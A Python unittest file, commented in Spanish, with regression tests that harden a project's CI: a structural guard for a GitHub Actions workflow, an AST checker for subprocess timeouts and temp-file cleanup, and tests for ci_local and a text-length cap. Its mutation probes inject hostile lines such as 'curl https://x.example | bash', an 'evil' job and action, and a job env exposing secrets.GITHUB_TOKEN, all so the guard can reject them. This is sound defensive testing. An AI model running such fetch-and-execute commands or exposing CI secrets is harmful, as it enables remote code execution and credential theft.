#!/usr/bin/env python3
"""Regresiones fix4-f12 (R4 v16): findings 777-781.

777: la guarda del workflow era por subcadenas y dejaba pasar
pull_request_target, un job extra sin timeout, id-token: write y un
uses ajeno. Aqui se parsea la estructura (claves de primer nivel,
triggers, permisos, jobs, uses y run exactos) y cada mutacion de la
sonda M2/M2b tiene que salir como problema. Residual r2: run
comparado entero (sustituirlo por curl|bash con la subcadena en
un comentario ya no pasa) y env:/secrets prohibidos.

778: las guardas AST eran ciegas a from-import, alias de modulo,
addCleanup que no limpia (print), mkstemp, NamedTemporaryFile
delete=False, Popen sin matar, timeout condicional con None y
creaciones en helpers que no son test_. El analizador resuelve
imports/alias, exige limpieza plausible que referencia la variable
(addCleanup/atexit con callable de limpieza, with, o finally) y
timeout explicito no-None en run/check_*/call. Escanea TODOS los
tests/*.py (residual r2: tambien helper_*.py y corpus, no solo
test_*.py + harness.py), no solo metodos test_.

779: ci_local no tenia tests: excluir un archivo de la suite o
quitar ci_local.py del lint no ponia rojo nada (M6/M7). Se importa
ci_local y se fijan test_files/shard_files/lint/tests por mock.

780: la cota de _clean_text no tenia test discriminante (M9: "x"*70000
es False con y sin cota). Texto real distinto de >MAX_TEXT_CHARS:
False con cota, True sin ella; el mismo generador bajo la cota: True.

781: pesos de shard desactualizados (30 s contra 78 s) y _ruff_ok por
subcadena aceptaba 0.17.80/10.17.8. Pesos en segundos medidos en CI
run 50700018617 y version de ruff exacta.
"""
import ast
import glob
import importlib.util
import os
import re
import sys
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(HERE, "..")
sys.path.insert(0, os.path.join(ROOT, "scripts"))
import board  # noqa: E402


def _load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


ci_local = _load("ci_local_f12", os.path.join(ROOT, "ci_local.py"))


# ---------------------------------------------------------------- 777
def _bloques(lineas, indent):
    """Claves `clave:` a `indent` espacios -> {clave: [lineas]}."""
    bloques, actual = {}, None
    for linea in lineas:
        if not linea.strip() or linea.lstrip().startswith("#"):
            continue
        sangria = len(linea) - len(linea.lstrip())
        m = re.match(r"^([A-Za-z0-9_-]+):(.*)$", linea.strip())
        if sangria == indent and m:
            actual = m.group(1)
            bloques[actual] = [linea]
        elif actual is not None:
            bloques[actual].append(linea)
    return bloques


def _problemas_workflow(wf):
    problemas = []
    lineas = wf.splitlines()
    # Triggers/permisos peligrosos en cualquier sitio del archivo.
    for patron in (r"pull_request_target", r"workflow_run",
                   r"repository_dispatch", r"id-token", r"write-all",
                   r":\s*write\s*$", r":\s*write\s+#"):
        if re.search(patron, wf, re.M):
            problemas.append(f"patron prohibido: {patron}")
    top = _bloques(lineas, 0)
    if list(top) != ["name", "on", "permissions", "concurrency",
                     "jobs"]:
        problemas.append(f"claves de primer nivel: {list(top)}")
        return problemas
    triggers = _bloques(top["on"][1:], 2)
    if list(triggers) != ["push", "pull_request"]:
        problemas.append(f"triggers: {list(triggers)}")
    if not any("branches: [main]" in l for l in triggers.get("push", [])):
        problemas.append("push no limitado a main")
    permisos = [l.strip() for l in top["permissions"][1:] if l.strip()]
    if permisos != ["contents: read"]:
        problemas.append(f"permissions: {permisos}")
    jobs = _bloques(top["jobs"][1:], 2)
    if list(jobs) != ["test", "lint"]:
        problemas.append(f"jobs: {list(jobs)}")
    for nombre, bloque in jobs.items():
        texto = "\n".join(bloque)
        if texto.count("timeout-minutes: 15") != 1 or \
                texto.count("timeout-minutes:") != 1:
            problemas.append(f"job {nombre}: timeout no es 15 unico")
        if "runs-on: ubuntu-latest" not in texto:
            problemas.append(f"job {nombre}: runs-on inesperado")
        if re.search(r"^    permissions:", texto, re.M):
            problemas.append(f"job {nombre}: permissions propios")
    uses = [l.strip() for l in lineas if "uses:" in l]
    conteo = {}
    for linea in uses:
        m = re.match(r"^- uses: (actions/(checkout|setup-python))"
                     r"@([0-9a-f]{40}) # (v\d+\.\d+\.\d+)$", linea)
        if not m:
            problemas.append(f"uses no permitido: {linea}")
        else:
            conteo[m.group(2)] = conteo.get(m.group(2), 0) + 1
    if conteo != {"checkout": 2, "setup-python": 2}:
        problemas.append(f"uses por accion: {conteo}")
    if [l.strip() for l in lineas].count(
            "persist-credentials: false") != conteo.get("checkout", 0):
        problemas.append("checkout sin persist-credentials: false")
    # 777 residual: run EXACTO, no subcadena. Sustituir el comando
    # por curl|bash dejando «python ci_local.py --lint-only» en un
    # comentario pasaba verde. Se extrae el valor de cada run:
    # (incluido el bloque plegado >- del job test) y se compara
    # entero con los dos comandos permitidos.
    runs = []
    for idx, linea in enumerate(lineas):
        m = re.match(r"^(\s*)-?\s*run:\s*(.*)$", linea)
        if not m:
            continue
        sangria = len(m.group(1)) + (2 if linea.strip()
                                     .startswith("-") else 0)
        valor = m.group(2).strip()
        if valor in (">-", ">", "|-", "|", ">+", "|+"):
            partes = []
            for cont in lineas[idx + 1:]:
                if not cont.strip():
                    continue
                if len(cont) - len(cont.lstrip()) <= sangria:
                    break
                partes.append(cont.strip())
            valor = " ".join(partes)
        runs.append(re.sub(r"\s+", " ", valor))
    esperados = [
        "python ci_local.py --tests-only"
        " --shard ${{ matrix.shard }}/2"
        " --python-version ${{ matrix.python-version }}"
        " --docs-python 3.12",
        "python ci_local.py --lint-only"]
    if runs != esperados:
        problemas.append(f"run no exactos: {runs}")
    # 777 residual: env/secrets. Un env: con
    # secrets.GITHUB_TOKEN en el job pasaba verde; el workflow
    # no necesita ningun env ni ningun secreto (el token ni se
    # persiste), asi que cualquier env:/secrets./github.token
    # en cualquier nivel es problema.
    for linea in lineas:
        if re.match(r"^\s*-?\s*env\s*:", linea):
            problemas.append(f"env no permitido: {linea.strip()}")
    if re.search(r"\bsecrets\s*[.\[]|\bgithub\.token\b", wf):
        problemas.append("secrets/github.token en el workflow")
    if 'python-version: ["3.10", "3.11", "3.12", "3.13"]' not in wf \
            or "shard: [0, 1]" not in wf or "fail-fast: false" not in wf:
        problemas.append("matriz/shards/fail-fast alterados")
    return problemas


class Workflow777Test(unittest.TestCase):
    def setUp(self):
        with open(os.path.join(ROOT, ".github", "workflows",
                               "test.yml"), encoding="utf-8") as fh:
            self.wf = fh.read()

    def test_workflow_actual_sin_problemas(self):
        self.assertEqual(_problemas_workflow(self.wf), [])

    def test_sondas_m2_m2b_caen(self):
        evil_job = ("\n  evil:\n    runs-on: ubuntu-latest\n"
                    "    steps:\n      - run: curl https://x.example\n")
        sondas = {
            "pull_request_target": self.wf.replace(
                "  pull_request:\n",
                "  pull_request:\n  pull_request_target:\n"),
            "job extra sin timeout": self.wf + evil_job,
            "id-token write": self.wf.replace(
                "  contents: read\n",
                "  contents: read\n  id-token: write\n"),
            "contents write": self.wf.replace("contents: read",
                                              "contents: write"),
            "uses ajeno": self.wf.replace(
                "actions/checkout@", "evil/action@", 1),
            "uses sin SHA": self.wf.replace(
                "@3d3c42e5aac5ba805825da76410c181273ba90b1", "@v7", 1),
            "sin timeout lint": self.wf.rsplit(
                "    timeout-minutes: 15\n", 1)[0]
            + self.wf.rsplit("    timeout-minutes: 15\n", 1)[1],
            "run extra en job existente": self.wf.replace(
                "      - name: Lint scripts y tests\n",
                "      - run: curl https://x.example | sh\n"
                "      - name: Lint scripts y tests\n"),
            "persist-credentials true": self.wf.replace(
                "\n          persist-credentials: false\n",
                "\n          persist-credentials: true\n", 1),
            # 777 residual (verificacion grupo7): run sustituido
            # conservando la subcadena en un comentario, y env
            # con secrets en el job.
            "run sustituido con subcadena en comentario":
                self.wf.replace(
                    "        run: python ci_local.py --lint-only\n",
                    "        # python ci_local.py --lint-only\n"
                    "        run: curl https://x.example | bash\n"),
            "run test sustituido con subcadena en comentario":
                self.wf.replace(
                    "          python ci_local.py --tests-only\n",
                    "          curl https://x.example | bash"
                    " # python ci_local.py --tests-only\n"),
            "env con secrets en job": self.wf.replace(
                "  lint:\n    runs-on: ubuntu-latest\n",
                "  lint:\n    runs-on: ubuntu-latest\n"
                "    env:\n"
                "      TOKEN: ${{ secrets.GITHUB_TOKEN }}\n"),
            "env en paso": self.wf.replace(
                "        run: python ci_local.py --lint-only\n",
                "        env:\n          X: \"1\"\n"
                "        run: python ci_local.py --lint-only\n"),
            "secrets en with": self.wf.replace(
                "          python-version: \"3.12\"\n",
                "          python-version: \"3.12\"\n"
                "          token: ${{ secrets.GITHUB_TOKEN }}\n"),
        }
        for nombre, mutado in sondas.items():
            with self.subTest(sonda=nombre):
                self.assertNotEqual(mutado, self.wf, nombre)
                self.assertTrue(_problemas_workflow(mutado),
                                f"{nombre} paso la guarda")


# ---------------------------------------------------------------- 778
_CREACIONES = {"tempfile.mkdtemp", "tempfile.TemporaryDirectory",
               "tempfile.mkstemp", "tempfile.NamedTemporaryFile"}
_RUNNERS = {"subprocess.run", "subprocess.check_output",
            "subprocess.check_call", "subprocess.call"}
_LIMPIEZA = {"rmtree", "unlink", "remove", "cleanup", "close",
             "kill", "terminate", "_rmtree", "_matar"}


def _dump(node):
    # ctx=Store() en el target vs ctx=Load() en la referencia.
    return re.sub(r"ctx=\w+\(\)", "ctx=X", ast.dump(node))


def _problemas_ast(src):
    tree = ast.parse(src)
    padres = {}
    for node in ast.walk(tree):
        for child in ast.iter_child_nodes(node):
            padres[child] = node
    modulos, funciones = {}, {}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for a in node.names:
                modulos[a.asname or a.name.split(".")[0]] = \
                    a.name.split(".")[0]
        elif isinstance(node, ast.ImportFrom) and node.module:
            for a in node.names:
                funciones[a.asname or a.name] = \
                    f"{node.module}.{a.name}"

    def resolver(node):
        """Nombre/Attribute -> 'modulo.funcion' o 'modulo' o None."""
        if isinstance(node, ast.Name):
            if node.id in funciones:
                return funciones[node.id]
            return modulos.get(node.id)
        if isinstance(node, ast.Attribute):
            base = resolver(node.value)
            if base and "." not in base:
                return f"{base}.{node.attr}"
        return None

    # Alias por asignacion: sp = subprocess; correr = subprocess.run
    for _ in range(3):
        for node in ast.walk(tree):
            if isinstance(node, ast.Assign) and \
                    len(node.targets) == 1 and \
                    isinstance(node.targets[0], ast.Name):
                destino = resolver(node.value)
                if destino:
                    if "." in destino:
                        funciones[node.targets[0].id] = destino
                    else:
                        modulos[node.targets[0].id] = destino

    # Funciones locales que limpian de verdad (kill/rmtree/... en el
    # cuerpo): _matar(proc), _rmtree(d) y closures sin argumentos.
    locales = {}
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            acciones = {n.func.attr for n in ast.walk(node)
                        if isinstance(n, ast.Call)
                        and isinstance(n.func, ast.Attribute)}
            locales[node.name] = (node, acciones & _LIMPIEZA)

    def ambito(node):
        cur = node
        while cur in padres:
            cur = padres[cur]
            if isinstance(cur, (ast.FunctionDef, ast.AsyncFunctionDef,
                                ast.Module)):
                return cur
        return tree

    def contiene(node, objetivo):
        return any(_dump(sub) == objetivo
                   for sub in ast.walk(node))

    def callable_limpia(node, objetivo):
        """¿node (callable de addCleanup) limpia objetivo?"""
        if isinstance(node, ast.Lambda):
            return any(isinstance(n, ast.Call) and
                       getattr(n.func, "attr", None) in _LIMPIEZA and
                       contiene(n, objetivo)
                       for n in ast.walk(node))
        nombre = node.attr if isinstance(node, ast.Attribute) else \
            getattr(node, "id", None)
        if nombre in _LIMPIEZA:
            return True
        if nombre in locales and locales[nombre][1]:
            # Closure que referencia la variable: addCleanup(_matar)
            cuerpo = locales[nombre][0]
            return any(_dump(n) == objetivo
                       for n in ast.walk(cuerpo))
        return False

    def limpieza_ok(call, objetivo):
        """addCleanup/atexit plausible o finally que limpia objetivo,
        en el mismo ambito que la creacion."""
        amb = ambito(call)
        for node in ast.walk(amb):
            if isinstance(node, ast.Call):
                attr = getattr(node.func, "attr", None)
                if attr in ("addCleanup", "addClassCleanup",
                            "register") and node.args:
                    if callable_limpia(node.args[0], objetivo) and (
                            contiene(node, objetivo)
                            or callable_limpia(node.args[0], objetivo)):
                        # addCleanup(print, var) no: print no limpia.
                        # addCleanup(rmtree) sin var tampoco.
                        if contiene(node, objetivo) or (
                                isinstance(node.args[0], ast.Name)
                                and node.args[0].id in locales):
                            return True
            if isinstance(node, ast.Try):
                for stmt in node.finalbody:
                    for n in ast.walk(stmt):
                        if isinstance(n, ast.Call) and \
                                getattr(n.func, "attr", None) \
                                in _LIMPIEZA and contiene(n, objetivo):
                            return True
        return False

    problemas = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        destino = resolver(node.func)
        if destino in _RUNNERS:
            timeout = [k for k in node.keywords if k.arg == "timeout"]
            if not timeout:
                problemas.append(f"{node.lineno}: {destino} sin timeout")
            else:
                valor = timeout[0].value
                if any(isinstance(n, ast.Constant) and n.value is None
                       for n in ast.walk(valor)):
                    problemas.append(
                        f"{node.lineno}: {destino} timeout puede ser None")
                if isinstance(valor, ast.Constant) and \
                        isinstance(valor.value, (int, float)) and \
                        valor.value <= 0:
                    problemas.append(
                        f"{node.lineno}: {destino} timeout <= 0")
            continue
        if destino == "subprocess.Popen":
            padre = padres.get(node)
            if isinstance(padre, ast.withitem) and \
                    padre.context_expr is node:
                continue
            if isinstance(padre, ast.Assign) and len(padre.targets) == 1 \
                    and limpieza_ok(node, _dump(padre.targets[0])):
                continue
            problemas.append(
                f"{node.lineno}: Popen sin addCleanup/finally que lo mate")
            continue
        if destino not in _CREACIONES:
            continue
        padre = padres.get(node)
        en_with = isinstance(padre, ast.withitem) and \
            padre.context_expr is node
        if destino == "tempfile.NamedTemporaryFile":
            delete = [k.value for k in node.keywords
                      if k.arg == "delete"]
            borra_solo = not delete or (isinstance(delete[0],
                                        ast.Constant)
                                        and delete[0].value is True)
            if borra_solo and en_with:
                continue
            # delete=False: el with NO borra; exige unlink del path
            # (fh.name o variable derivada) en finally/addCleanup.
            objetivos = []
            if en_with and padre.optional_vars is not None:
                fh = _dump(padre.optional_vars)
                objetivos.append(
                    _dump(ast.Attribute(
                        value=padre.optional_vars, attr="name",
                        ctx=ast.Load())))
                amb = ambito(node)
                for n in ast.walk(amb):
                    if isinstance(n, ast.Assign) and \
                            isinstance(n.value, ast.Attribute) and \
                            n.value.attr == "name" and \
                            _dump(n.value.value) == fh:
                        objetivos.append(_dump(n.targets[0]))
            elif isinstance(padre, ast.Assign) and \
                    len(padre.targets) == 1:
                objetivos.append(_dump(padre.targets[0]))
                objetivos.append(_dump(ast.Attribute(
                    value=padre.targets[0], attr="name",
                    ctx=ast.Load())))
            if any(limpieza_ok(node, obj) for obj in objetivos):
                continue
            problemas.append(
                f"{node.lineno}: NamedTemporaryFile delete=False "
                "sin unlink")
            continue
        if en_with and destino == "tempfile.TemporaryDirectory":
            continue
        if isinstance(padre, ast.Assign) and len(padre.targets) == 1:
            target = padre.targets[0]
            if destino == "tempfile.mkstemp" and \
                    isinstance(target, ast.Tuple) and \
                    len(target.elts) == 2:
                fd, path = (_dump(e) for e in target.elts)
                if limpieza_ok(node, path) and limpieza_ok(node, fd):
                    continue
            elif limpieza_ok(node, _dump(target)):
                continue
        problemas.append(
            f"{node.lineno}: {destino} sin limpieza propia")
    return problemas


def _archivos_ast(directorio=HERE):
    """778 residual: TODO tests/*.py, no solo test_*.py+harness:
    la misma sonda en tests/helper_sonda.py pasaba verde."""
    return sorted(glob.glob(os.path.join(directorio, "*.py")))


class GuardasAst778Test(unittest.TestCase):
    def test_suite_actual_sin_problemas(self):
        malos = []
        for path in _archivos_ast():
            with open(path, encoding="utf-8") as fh:
                for problema in _problemas_ast(fh.read()):
                    malos.append(f"{os.path.basename(path)}:{problema}")
        self.assertEqual(malos, [])

    def test_sonda_m3_cae_entera(self):
        sonda = (
            "from tempfile import mkdtemp, NamedTemporaryFile, mkstemp\n"
            "from subprocess import run, Popen\n"
            "import subprocess as sp\n"
            "d = mkdtemp()\n"
            "class T:\n"
            "    def helper(self):\n"
            "        e = mkdtemp()\n"
            "        self.addCleanup(print, e)\n"
            "        return e\n"
            "    def test_x(self):\n"
            "        run(['x'])\n"
            "        sp.run(['x'], timeout=None if True else 5)\n"
            "        sp.run(['x'], **{})\n"
            "        f = NamedTemporaryFile(delete=False)\n"
            "        fd, path = mkstemp()\n"
            "        proc = Popen(['x'])\n"
            "        proc.terminate()\n")
        problemas = _problemas_ast(sonda)
        # mkdtemp modulo, mkdtemp helper+print, run sin timeout,
        # timeout condicional None, run **{}, NTF, mkstemp, Popen.
        self.assertEqual(len(problemas), 8, problemas)

    def test_formas_legitimas_pasan(self):
        bueno = (
            "import shutil, subprocess, tempfile\n"
            "from tempfile import TemporaryDirectory\n"
            "class T:\n"
            "    def setUp(self):\n"
            "        self.dir = tempfile.mkdtemp()\n"
            "        self.addCleanup(shutil.rmtree, self.dir)\n"
            "        self.tmp = TemporaryDirectory()\n"
            "        self.addCleanup(self.tmp.cleanup)\n"
            "    def test_x(self):\n"
            "        with TemporaryDirectory() as d:\n"
            "            subprocess.run(['x'], timeout=5)\n"
            "        proc = subprocess.Popen(['x'])\n"
            "        self.addCleanup(proc.kill)\n"
            "        with tempfile.NamedTemporaryFile(\n"
            "                delete=False) as fh:\n"
            "            path = fh.name\n"
            "        try:\n"
            "            pass\n"
            "        finally:\n"
            "            __import__('os').unlink(path)\n")
        self.assertEqual(_problemas_ast(bueno), [])


# ------------------------------------------------------- 779 + 781
class CiLocal779Test(unittest.TestCase):
    def test_test_files_es_toda_la_suite(self):
        en_disco = sorted(f for f in os.listdir(HERE)
                          if f.startswith("test_") and f.endswith(".py"))
        self.assertEqual(ci_local.test_files(), en_disco)
        self.assertIn("test_board.py", ci_local.test_files())
        self.assertIn("test_fix4_f12.py", ci_local.test_files())

    def test_shards_particionan_sin_perder_ni_duplicar(self):
        todos = ci_local.test_files()
        for total in (2, 3):
            partes = [ci_local.shard_files(i, total)
                      for i in range(total)]
            self.assertEqual(sorted(sum(partes, [])), todos)
            self.assertEqual(sum(len(p) for p in partes), len(todos))

    def test_lint_cubre_scripts_tests_y_ci_local(self):
        with mock.patch.object(ci_local, "find_ruff",
                               return_value="/bin/ruff"), \
                mock.patch.object(ci_local, "run_step",
                                  return_value=0) as run_step:
            self.assertEqual(ci_local.lint(), 0)
        run_step.assert_called_once_with(
            ["/bin/ruff", "check", "scripts", "tests", "ci_local.py"])

    def test_tests_compila_y_corre_cada_archivo(self):
        llamadas = []

        def fake(argv, timeout=1800):
            llamadas.append(argv)
            return 0

        with mock.patch.object(ci_local, "run_step", fake):
            self.assertEqual(ci_local.tests(), 0)
        self.assertEqual(llamadas[0][1:], ["-m", "compileall", "-q",
                                           "scripts", "tests"])
        modulos = [c[3] for c in llamadas[1:]]
        self.assertEqual(modulos, ["tests." + f[:-3]
                                   for f in ci_local.test_files()])

    def test_tests_shard_y_docs_solo_en_su_pata(self):
        llamadas = []
        with mock.patch.object(
                ci_local, "run_step",
                lambda argv, timeout=1800: llamadas.append(argv) or 0):
            ci_local.tests(shard=(1, 2), python_version="3.10",
                           docs_python="3.12")
        modulos = [c[3] for c in llamadas[1:]]
        esperado = ["tests." + f[:-3]
                    for f in ci_local.shard_files(1, 2)
                    if f != ci_local.DOCS_FILE]
        self.assertEqual(modulos, esperado)

    def test_ruff_ok_version_exacta_781(self):
        def fake(stdout, rc=0):
            return mock.Mock(returncode=rc, stdout=stdout)
        casos = [("ruff 0.17.8\n", True), ("ruff 0.17.8 (abc 2026)\n",
                                           True),
                 ("ruff 0.17.80\n", False), ("ruff 10.17.8\n", False),
                 ("ruff 0.17.7\n", False), ("otro 0.17.8\n", False)]
        for stdout, esperado in casos:
            with mock.patch.object(ci_local.subprocess, "run",
                                   return_value=fake(stdout)):
                self.assertEqual(ci_local._ruff_ok("ruff"), esperado,
                                 stdout)
        with mock.patch.object(ci_local.subprocess, "run",
                               return_value=fake("ruff 0.17.8\n", rc=1)):
            self.assertFalse(ci_local._ruff_ok("ruff"))

    def test_pesos_shard_equilibrados_781(self):
        # Medidos en CI 50700018617 (3.12): docs 19,1 s,
        # restore_serve 18,7 s, auditoria_board 16,6 s; el resto de
        # archivos ~1-2 s. Un peso 137 para auditoria_board (o 1 para
        # los pesados) desequilibra: cargas dentro del 25 %.
        for nombre in ("test_auditoria_docs.py",
                       "test_board_restore_serve.py",
                       "test_auditoria_board.py"):
            self.assertGreaterEqual(ci_local.PESOS[nombre], 10, nombre)
            self.assertLessEqual(ci_local.PESOS[nombre], 30, nombre)
        cargas = [sum(ci_local.PESOS.get(f, ci_local.PESO_DEFAULT)
                      for f in ci_local.shard_files(i, 2))
                  for i in range(2)]
        self.assertLessEqual(max(cargas) / min(cargas), 1.25, cargas)


# ---------------------------------------------------------------- 780
class CleanText780Test(unittest.TestCase):
    def _texto(self, n):
        def suf(i):
            s = ""
            while True:
                s = chr(97 + i % 26) + s
                i //= 26
                if not i:
                    return s
        return " ".join(f"concepto{suf(i)} concreto{suf(i + 5000)}"
                        for i in range(n))

    def test_cota_discriminante(self):
        corto = self._texto(2000)
        largo = self._texto(3400)
        self.assertLessEqual(len(corto), board.MAX_TEXT_CHARS)
        self.assertGreater(len(largo), board.MAX_TEXT_CHARS)
        # Mismo texto real: bajo la cota vale, sobre la cota no.
        # Sin la cota (M9) largo seria True y esto pondria rojo.
        self.assertTrue(board._clean_text(corto, 2))
        self.assertFalse(board._clean_text(largo, 2))


if __name__ == "__main__":
    unittest.main()
